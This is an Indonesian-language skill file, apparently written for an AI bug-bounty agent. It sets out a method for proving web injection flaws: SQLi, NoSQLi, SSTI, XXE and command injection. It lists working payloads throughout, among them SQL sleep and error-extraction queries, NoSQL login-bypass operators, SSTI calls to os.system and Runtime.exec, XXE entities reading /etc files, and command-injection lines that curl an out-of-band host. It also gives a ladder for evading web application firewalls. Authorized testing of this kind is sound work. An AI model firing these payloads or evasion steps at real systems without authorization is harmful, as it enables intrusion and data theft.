---
name: web2-injection-sqli-ssti
description: Metodologi WAF-aware untuk menemukan dan membuktikan injeksi web2 — boolean-based, error-based, time-based (kontrol timing 3x anti-FP), ORDER BY / GROUP BY / JSON-filter DSL injection, NoSQLi, SSTI, XXE, dan CmdI — plus standar bukti yang diterima Verifikator.
---

# Web2 Injection: SQLi, NoSQLi, SSTI, XXE, CmdI (WAF-aware)

Skill ini dipakai saat ada **parameter dinamis apa pun** yang nilainya masuk ke
query/logika server: query string, body JSON/form, path segment, header
(`X-Forwarded-*`, `Sort`, `Filter`), cookie, atau nama/nilai field di endpoint
filter, sort, search, export, dan report.

Prinsipnya: **temuan injeksi hanya sah bila diferensial dan deterministik**.
Satu request aneh bukan bukti; tiga kali pengulangan yang konsisten dengan
kontrol pembanding baru bukti.

## 0. Pemicu Cepat

| Permukaan | Kelas yang diuji |
| :--- | :--- |
| `?id=`, `?q=`, `?filter=`, `?sort=`, `?order=`, `?export=`, `?page=` | SQLi boolean/error/time, ORDER BY/GROUP BY injection |
| Body JSON `{"field":"x"}`, `{"filter":{"...":...}}` | JSON-filter DSL, NoSQLi operator injection |
| Endpoint laporan/export (`/export`, `/report`, `/download`) | SQLi di klausa ORDER BY / kolom sort |
| Template rendering (nama, pesan, email, halaman kustom) | SSTI |
| Ingest XML/SOAP/SAML/`.docx`/SVG/feed | XXE (in-band + OOB) |
| Fitur ping/DNS-lookup/convert/imagemagick/PDF | CmdI / argument injection |
| Login/registrasi/OTP dengan backend NoSQL | NoSQLi auth bypass |

## 1. Aturan Main

1. **Scope dulu**: hanya parameter pada host in-scope. Endpoint CDN/pihak ketiga bukan target.
2. **Baseline wajib**: catat 3 respons normal (status, panjang, hash body ternormalisasi, header, latensi) sebelum menyentuh payload.
3. **Rate & sopan**: maksimal ~5 req/detik per endpoint, `--threads ≤ 4`, beri jeda pada target produksi. Jangan `--risk=3` di luar izin.
4. **Non-destruktif**: dilarang `DROP`, `DELETE`, `UPDATE`, `xp_cmdshell` nyata, atau payload yang mengubah state. Ekstraksi data dibatasi bukti minimum (versi DB, `current_user`, 1–2 baris tabel uji).
5. **WAF-aware sejak awal**: deteksi WAF/rate limit (403/406/429, halaman challenge, `cf-ray`, `x-sucuri`) sebelum bombardir. WAF aktif = ganti ke pendekatan manual + encoding ladder, bukan retry buta.
6. **Bukti mentah selalu disimpan**: request/response utuh (method, path, header, body), timestamp, dan perintah yang dipakai — ke `/tmp/<intent_id>/`.

## 2. Parameter Discovery & Baseline

```sh
# parameter tersembunyi
arjun -u 'https://target/api/search?q=1' -m GET,POST --stable -oJ /tmp/arjun.json

# parameter historis (endpoint lama yang masih hidup)
gau --threads 5 target.example | grep '=' | sort -u > /tmp/urls.txt
waybackurls target.example | grep '=' | sort -u >> /tmp/urls.txt

# transport payload massal
cat /tmp/urls.txt | qsreplace 'FUZZ' > /tmp/fuzzed.txt
```

Simpan daftar parameter yang **berpengaruh** (mengubah hasil/urutan/jumlah baris/
waktu) — itulah kandidat injeksi, bukan semua parameter.

Baseline per parameter (3x), simpan dalam tabel:

```
param | status | len | sha256(body-normalized) | median_ms
```

Normalisasi body: buang token/CSRF/timestamp/nonce sebelum hashing, karena
perbedaan kecil itu bukan sinyal injeksi.

## 3. Boolean-Based (SQLi)

Uji pasangan **true/false** pada nilai yang sama-sama valid secara tipe:

```
id=1 AND 1=1      vs  id=1 AND 1=2
id=1' AND '1'='1  vs  id=1' AND '1'='2
{"id":"1"} vs {"id":"1 AND 1=2"}
```

Sah bila: pasangan true menghasilkan respons **identik dengan baseline**, pasangan
false menghasilkan respons **berbeda secara konsisten 3/3**, dan perbedaan itu
bukan 404/401/500 generik (uji juga `id=999999` untuk membedakan "tidak ada data"
dari "query rusak").

Jangan pakai `AND 1=0` sendirian: banyak aplikasi mengembalikan halaman kosong
yang sama untuk data yang tidak ada. Selalu sertakan kontrol `AND 1=1`.

## 4. Error-Based

```
id=1'                 -> syntax error?
id=1 AND 1=CAST('x' AS INT)
id=1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,VERSION(),0x7e)x FROM information_schema.tables GROUP BY x)y)
```

Sah bila pesan error **berisi data server** (versi DB, nama tabel/kolom, path),
bukan sekadar "500 Internal Server Error" atau halaman error generik WAF.
Simpan raw respons; error generik = bukan bukti, lanjut ke boolean/time.

## 5. Time-Based — Kontrol 3x (Wajib, Anti-FP)

Prosedur baku (tidak boleh disingkat):

1. Ukur **baseline** 3x pada parameter yang sama tanpa payload → `t_base[3]`.
2. Kirim payload delay **3x** → `t_sleep[3]`. Di antaranya sisipkan 1 request baseline (kontrol selang-seling).
3. Hitung `delta_i = t_sleep[i] - median(t_base)`.
4. **Lulus** hanya jika: semua `delta ≥ 0.8 × delay` (mis. delay 5s → delta ≥ 4s), **selisih antar `t_sleep` ≤ 20%**, dan tidak ada `t_base` yang ikut melonjak.
5. Ulangi sekali lagi dengan **delay berbeda** (mis. 5s lalu 8s). Rasio delta harus naik proporsional. Delay tetap = kemungkinan besar timeout/retry, bukan injeksi.
6. Jika endpoint punya cache/CDN, lakukan cache-busting (`_cb=<random>`) dan pastikan respons bukan dari cache.

```
id=1; SELECT SLEEP(5)         -- MySQL
id=1'; WAITFOR DELAY '0:0:5'  -- MSSQL
id=1; SELECT pg_sleep(5)      -- PostgreSQL
id=1 AND 1=(SELECT 1 FROM pg_sleep(5))
{"$where":"sleep(5000)"}       -- MongoDB blind
```

Catat juga **jitter jaringan**: kalau baseline sendiri bervariasi >1s, naikkan
delay ke 8–10s sebelum menyimpulkan apa pun.

## 6. ORDER BY / GROUP BY / JSON-Filter DSL

- **ORDER BY injection** (paling sering di endpoint `sort=`): uji indeks kolom
  (`sort=1`, `sort=2`, ... sampai error → jumlah kolom), lalu `sort=1,(SELECT SLEEP(5))`
  atau `sort=CASE WHEN (1=1) THEN 1 ELSE 2 END`.
- **GROUP BY**: `?group=1,(SELECT ...)`; amati error `subquery must return one column`
  atau perubahan agregasi — indikator kuat injeksi di klausa.
- **JSON filter DSL**: endpoint yang meneruskan `filter`/`where` mentah ke query
  builder (`{"field":"x","op":">","value":"1"}`). Uji operator tak terduga
  (`$ne`, `$gt`, `$where`, `$regex`, `$or`), field tak terdaftar, dan nesting
  (`$or:[{}]`) untuk kebocoran baris. Bukti: jumlah baris/tenant berubah, atau
  operator khusus lolos tanpa error validasi.
- Selalu bandingkan dengan `sort=1` / filter valid: bedakan "urutan berubah karena
  diizinkan" vs "query error karena injeksi".

## 7. NoSQLi (MongoDB dkk.)

- **Auth bypass / operator injection**: `username[$ne]=x&password[$ne]=x`,
  `{"username":{"$ne":null},"password":{"$ne":null}}`.
- **Boolean oracle**: `{"user":"admin","pass":{"$regex":"^a"}}` — bandingkan respons
  benar/salah 3x.
- **Blind time**: `{"$where":"sleep(5000)"}` atau `{ "$where": "this.a == 'x' || (function(){sleep(5000);return true})()" }` dengan protokol kontrol 3x di bagian 5.
- Bukti minimal: login/daftar baris berbeda antar operator, atau waktu yang naik
  proporsional. Refleksi payload di body **bukan** bukti.

## 8. SSTI

1. **Deteksi polyglot** di setiap field yang tampil kembali (nama, judul, komentar, email, template email, nama file):
   `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`, `@(7*7)`, `{{7*'7'}}`.
2. **Fingerprint engine** dari hasil evaluasi: `49` (Jinja2/Twig/Nunjucks), `7777777` (Jinja2 dengan `{{7*'7'}}`), error khas (`Twig\Error`, `freemarker`, `Velocity`).
3. **Blind SSTI**: kalau output tidak terlihat, pakai OOB — `{{''.__class__}}` tidak boleh; gunakan
   `{{cycler.__init__.__globals__.os.system('nslookup <token>.oob')}}` (Jinja2) atau
   `${T(java.lang.Runtime).getRuntime().exec('...')}` (Spring) dengan `oob_probe` untuk callback.
4. Bukti sah = **hasil evaluasi ekspresi** (49, nama file, hasil `id`) atau callback OOB bertimestamp.
   Payload yang hanya ter-refleksi utuh = bukan bukti (kemungkinan output encoding).

## 9. XXE

- Titik masuk: XML body (SOAP/REST XML), SAML assertion, file upload XML (`docx`, `xlsx`, `svg`), RSS/feed parser, import.
- **In-band**: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]>` lalu `<x>&e;</x>` — cari isi file di respons.
- **OOB**: `<!ENTITY % f SYSTEM "http://<token>.oob/x">` + `%f;` untuk memastikan parser benar-benar resolve entity eksternal. Wajib pakai `oob_probe`, catat timestamp callback.
- Bukti sah: isi file lokal terbaca, atau callback DNS/HTTP dari parser target. Error parsing saja = bukan bukti.
- Dilarang: payload "billion laughs"/entity expansion masif yang bisa mematikan layanan.

## 10. CmdI (Command Injection)

- **Separator ladder**: `;`, `|`, `||`, `&`, `&&`, newline, backtick, `$(...)`, `%0a`.
- **Blind time**: `; sleep 5` dengan protokol kontrol 3x (bagian 5) — bandingkan juga `; sleep 0` sebagai kontrol negatif.
- **OOB**: `; nslookup <token>.oob`, `; curl http://<token>.oob/` — bukti terkuat, catat callback.
- **Argument injection**: parameter yang masuk ke command line (`--output=`, `-o`, path file) — uji `--config /etc/passwd`, dan `$(...)` bila shell dipakai.
- Bukti sah: output perintah (`id`, `whoami`, `hostname`) di respons, atau callback OOB konsisten. Delay tanpa kontrol = bukan bukti.

## 11. Tangga Bypass WAF (urutkan, jangan lompat)

1. Ganti surface: query → body JSON → form-urlencoded → multipart → header → path segment.
2. Encoding: URL-encode, **double encode**, unicode escape (`\u0027`), HTML entity, base64 (jika aplikasi men-decode).
3. Sintaksis SQL: komentar inline (`/**/`), case campur (`SeLeCt`), whitespace alternatif (`%09`,`%0a`,`+`), `/*!50000SELECT*/`.
4. Fragmen logika: pecah kondisi jadi beberapa parameter, pakai `CASE`/`IF`/`BETWEEN`, ganti fungsi waktu (`SLEEP`→`BENCHMARK`→`pg_sleep`→`WAITFOR`).
5. Transport: HTTP/2, urutan header, TLS fingerprint Safari/Chrome lewat `flagship-py` (`curl_cffi`), atau sesi browser nyata (`mcp__browser__*`) lalu inject di dalam sesi itu.
6. Perlambat: 1 req / 2–5 detik, jitter acak, ganti IP/egress bila diizinkan program.

Tool: `sqlmap --tamper=space2comment,between,charencode --delay=2 --random-agent` dan
`ghauri --confirm --headers '...'` sebagai pembanding (ghauri sering lolos saat sqlmap diblokir).

## 12. Gerbang Anti-False-Positive (Sebelum `report_finding`)

Temuan injeksi **tidak boleh** dilaporkan bila salah satu ini benar:

- Respons berbeda hanya karena status 404/401/500 generik, soft-404, atau catch-all route.
- Perbedaan boolean hanya muncul 1–2 kali dari 3 percobaan, atau berbeda pada payload kontrol juga.
- Time-based tanpa kontrol baseline 3x dan tanpa pengulangan delay kedua.
- Time-based yang deltanya tidak proporsional dengan delay (mis. 5s→+4s, 8s→+4s).
- Payload hanya ter-refleksi/di-escape, tanpa evaluasi (`js_executed=false`, output ter-encode).
- Error message generik tanpa data server.
- Delay berasal dari rate limit/halaman challenge WAF (cek header & body challenge).

Setiap klaim wajib menyertakan **pasangan kontrol** (A/B), bukan hanya respons positif.

## 13. Standar Bukti untuk Verifikator

Kirim lewat `report_finding` dengan minimal:

| Kelas | Bukti minimum |
| :--- | :--- |
| Boolean SQLi | 3 pasang request true/false + respons (status, len, hash body), kontrol `1=1` vs `1=2`, kontrol data-tidak-ada |
| Error SQLi | raw respons berisi error DB + payload pemicu + versi/nama objek yang bocor |
| Time SQLi | tabel `t_base[3]`, `t_sleep[3]`, delta, pengulangan delay kedua (5s & 8s), perintah persis |
| ORDER BY/GROUP BY | indeks kolom yang error, efek agregasi, atau perubahan jumlah baris + pembanding sort valid |
| JSON-filter DSL | body request + body respons yang membuktikan operator/field tak sah dieksekusi |
| NoSQLi | body operator + respons berbeda (login/tenant/jumlah baris) 3x, atau blind time dengan protokol 3x |
| SSTI | hasil evaluasi ekspresi (mis. `49`) atau callback OOB bertimestamp |
| XXE | isi file lokal yang terbaca, atau callback OOB beserta timestamp + payload entity |
| CmdI | output perintah di respons, atau callback OOB; delay wajib dengan kontrol 3x |

Aturan tambahan:
- Simpan artefak mentah di `/tmp/<intent_id>/` dan sebutkan path-nya di evidence ringkas.
- Cantumkan **perintah reproduksi satu baris** (curl/sqlmap/ghauri) agar Verifikator bisa mengulang 1 pass.
- Sebutkan WAF/rate-limit yang aktif beserta buktinya, karena memengaruhi cara reproduksi.
- Jangan menyebut path server internal (`/opt/...`) atau identitas platform di laporan eksternal.

## 14. Severity & Kapan Berhenti

- Ekstraksi data lintas tenant/user, eksekusi perintah, atau baca file server → `critical`/`high` sesuai dampak nyata yang dibuktikan.
- Blind injection tanpa dampak terbukti → `medium` maksimum, sebutkan potensi eskalasi.
- Berhenti hanya bila: kontrol server-side terbukti konsisten (WAF + validasi tipe + parameterized query terverifikasi dari error pattern), atau seluruh ladder encoding/surface sudah dicoba dan dicatat.
- Jangan berhenti karena "terlihat aman" pada 1 payload; catat ladder yang sudah dicoba di `record_fact`.

## 15. Pemetaan Tool

| Kebutuhan | Tool |
| :--- | :--- |
| Parameter discovery | `arjun`, `katana`, `ffuf`, bundel JS (`webcrack`) |
| URL/parameter historis | `gau`, `waybackurls` |
| Transport payload massal | `qsreplace`, `ffuf` |
| SQLi dalam | `sqlmap` (`--technique=BEUST`, `--tamper`, `--dbms`) |
| SQLi WAF-aware / cepat | `ghauri` (`--confirm`, `--proxy`, `--headers`) |
| XSS refleksi/DOM | `dalfox` (`--waf-evasion`, `--blind`) |
| OOB (DNS/HTTP) | `oob_probe` |
| Replay/fingerprint WAF | `flagship-py` (`curl_cffi`), `httpx`, `mitmdump` |
| Sesi browser nyata | `mcp__browser__*` (Playwright) |
